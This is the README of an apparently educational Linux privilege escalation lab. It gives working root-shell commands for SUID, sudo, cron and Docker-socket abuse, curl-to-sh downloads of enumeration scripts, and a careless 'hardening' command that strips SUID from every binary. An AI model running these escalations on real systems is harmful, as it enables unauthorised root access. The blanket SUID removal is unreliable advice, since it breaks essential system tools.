# 🐧 Linux Privilege Escalation Lab

[![Educational Purpose](https://img.shields.io/badge/Purpose-Educational-blue.svg)](../../../README.md)
[![Linux](https://img.shields.io/badge/Platform-Linux-FCC624.svg)](https://linux.org/)
[![Privilege Escalation](https://img.shields.io/badge/Focus-PrivEsc-red.svg)](../README.md)

## 🎓 **Educational Lab Description**

This lab provides comprehensive Linux privilege escalation scenarios in a safe, controlled environment. Practice identifying and exploiting common misconfigurations, SUID binaries, kernel vulnerabilities, and service account weaknesses.

## 🚨 **SECURITY WARNING**

> **⚠️ These containers contain INTENTIONALLY VULNERABLE configurations!**
> 
> - Never deploy in production environments
> - Use only in isolated lab networks
> - Regular cleanup and monitoring required

## 🛠️ **Lab Deployment**

### **Docker Compose Setup:**
```bash
# Navigate to Linux privilege escalation lab
cd Labs/system-security/linux-privilege-esc

# Deploy vulnerable Linux containers
docker-compose up -d

# Access lab environment
docker exec -it linux-privesc-lab /bin/bash

# Start as low-privilege user
su - student  # password: student123
```

### **Container Configuration:**
```yaml
version: '3.8'
services:
  linux-privesc-basic:
    build: ./basic-privesc
    hostname: privesc-basic
    networks:
      - privesc-network
    volumes:
      - ./scenarios:/opt/scenarios:ro
    cap_add:
      - SYS_PTRACE  # For educational debugging
    
  linux-privesc-advanced:
    build: ./advanced-privesc
    hostname: privesc-advanced
    privileged: false
    networks:
      - privesc-network

networks:
  privesc-network:
    driver: bridge
    internal: true
```

## 📚 **Escalation Scenarios**

### **🔧 SUID Binary Exploitation**

**Vulnerable SUID Binaries:**
```bash
# Find SUID binaries
find / -perm -4000 2>/dev/null

# Common vulnerable SUID binaries included:
/usr/bin/find       # GTFOBins exploitation
/usr/bin/vim        # Editor privilege escalation
/usr/bin/nano       # Alternative editor exploit
/usr/bin/nmap       # Network mapper abuse
/usr/bin/python3    # Python privilege escalation
```

**Example Exploitation:**
```bash
# SUID find exploitation
/usr/bin/find /etc/passwd -exec /bin/bash -p \;

# SUID vim exploitation
/usr/bin/vim /etc/passwd
:set shell=/bin/bash
:shell

# SUID python exploitation
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

### **⚙️ Sudo Misconfigurations**

**Sudo Privilege Analysis:**
```bash
# Check sudo permissions
sudo -l

# Common misconfigurations included:
# student ALL=(ALL) NOPASSWD: /usr/bin/vi
# student ALL=(root) /bin/cat /etc/shadow
# student ALL=(ALL) /usr/bin/find
```

**Exploitation Examples:**
```bash
# Sudo vim exploitation
sudo /usr/bin/vi /etc/passwd
:!/bin/bash

# Sudo find exploitation
sudo /usr/bin/find /etc -name "passwd" -exec /bin/bash \;

# Sudo environment variable abuse
sudo LD_PRELOAD=/tmp/evil.so program
```

### **📅 Cron Job Abuse**

**Cron Vulnerability Scenarios:**
```bash
# Analyze cron jobs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l

# Common misconfigurations:
# */5 * * * * root /opt/backup.sh
# World-writable script execution
```

**Exploitation Techniques:**
```bash
# Writable cron script modification
echo '#!/bin/bash' > /opt/backup.sh
echo 'cp /bin/bash /tmp/rootbash' >> /opt/backup.sh
echo 'chmod +s /tmp/rootbash' >> /opt/backup.sh

# Wait for cron execution, then:
/tmp/rootbash -p
```

### **🐳 Container Escape**

**Container-Specific Escalations:**
```bash
# Check for container environment
cat /proc/1/cgroup | grep docker
ls -la /.dockerenv

# Container escape techniques:
# 1. Privileged container escape
# 2. Docker socket mounting abuse
# 3. Capability abuse
```

**Docker Socket Abuse:**
```bash
# Check for Docker socket access
ls -la /var/run/docker.sock

# If accessible, escape to host
docker run -v /:/host -it alpine chroot /host bash
```

## 🎯 **Enumeration Methodology**

### **Phase 1: System Information**
```bash
# Basic system enumeration
whoami && id
uname -a
cat /etc/os-release
env
history

# Process analysis
ps aux
ps -ef
top
```

### **Phase 2: File System Analysis**
```bash
# Permission analysis
find / -perm -4000 2>/dev/null          # SUID binaries
find / -perm -2000 2>/dev/null          # SGID binaries
find / -type f -perm -002 2>/dev/null   # World-writable files
find / -type d -perm -002 2>/dev/null   # World-writable directories

# Configuration files
find /etc -name "*.conf" 2>/dev/null
find /home -name "*.txt" -o -name "*.bak" 2>/dev/null
```

### **Phase 3: Service Analysis**
```bash
# Service enumeration
systemctl list-units --type=service
service --status-all
netstat -tulpn
ss -tulpn

# Log analysis
find /var/log -name "*.log" 2>/dev/null
journalctl --no-pager
```

### **Phase 4: Automated Enumeration**
```bash
# LinPEAS (Linux Privilege Escalation Awesome Script)
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# LinEnum
curl -L https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh | sh

# Linux Smart Enumeration
curl -L https://github.com/diego-treitos/linux-smart-enumeration/raw/master/lse.sh | sh
```

## 🔍 **Common Vulnerability Patterns**

### **Kernel Exploits:**
```bash
# Check kernel version
uname -r

# Search for kernel exploits
searchsploit linux kernel 4.15.0  # Example version

# Common kernel exploits included:
# - CVE-2017-16995 (Ubuntu 16.04)
# - CVE-2019-13272 (ptrace_link)
# - CVE-2021-4034 (PwnKit/polkit)
```

### **Service Account Abuse:**
```bash
# Service configuration analysis
find /etc -name "*.service" 2>/dev/null
systemctl cat service-name

# Common misconfigurations:
# - Services running as root
# - Weak file permissions on service files
# - Insecure service configurations
```

### **Library Hijacking:**
```bash
# LD_LIBRARY_PATH abuse
echo $LD_LIBRARY_PATH
ldd /usr/bin/program

# LD_PRELOAD exploitation
export LD_PRELOAD=/tmp/evil.so
```

## 📊 **Skill Development Path**

### **Beginner (Week 1-2):**
```
Basic Concepts:
[ ] Linux file permissions understanding
[ ] SUID/SGID binary identification
[ ] Basic sudo configuration analysis
[ ] Simple cron job enumeration

Practical Skills:
- Manual enumeration techniques
- Basic SUID binary exploitation
- Simple sudo abuse scenarios
- File permission analysis
```

### **Intermediate (Week 3-4):**
```
Advanced Concepts:
[ ] Kernel exploit identification
[ ] Service configuration analysis
[ ] Advanced sudo bypassing
[ ] Container escape basics

Practical Skills:
- Automated enumeration tools
- Kernel exploit compilation
- Service account exploitation
- Basic container security
```

### **Advanced (Week 5-6):**
```
Expert Concepts:
[ ] Custom exploit development
[ ] Advanced container escapes
[ ] Bypass modern protections
[ ] Persistence mechanisms

Practical Skills:
- Binary analysis and exploitation
- Advanced persistence techniques
- Modern Linux security bypassing
- Custom tool development
```

## 🛡️ **Defensive Techniques**

### **Prevention Strategies:**
```bash
# System hardening
# Remove unnecessary SUID binaries
find / -perm -4000 -exec chmod u-s {} \;

# Secure sudo configuration
visudo
# Principle of least privilege

# Service hardening
systemctl disable unnecessary-service
systemctl mask dangerous-service

# File permission hardening
chmod 644 /etc/crontab
chown root:root /etc/cron.*
```

### **Detection Methods:**
```bash
# Monitoring tools
ausearch -k privilege_escalation
journalctl -u auditd
tail -f /var/log/auth.log

# Process monitoring
pspy64  # Monitor processes without root
```

## 📞 **Support & Resources**

### **Educational Resources:**
- 📚 **GTFOBins**: https://gtfobins.github.io/
- 🎓 **HackTricks**: https://book.hacktricks.xyz/
- 🏆 **PayloadsAllTheThings**: Linux privilege escalation

### **Tools & Scripts:**
- 🔧 **LinPEAS**: Automated enumeration
- 💻 **LinEnum**: Comprehensive enumeration
- 📖 **LSE**: Linux Smart Enumeration
- 🎯 **pspy**: Process monitoring without root

---

> **Remember**: Privilege escalation is often the critical step in system compromise. Understanding these techniques helps build stronger defensive strategies and system hardening practices.

**Escalate Knowledge, Elevate Security! 🐧**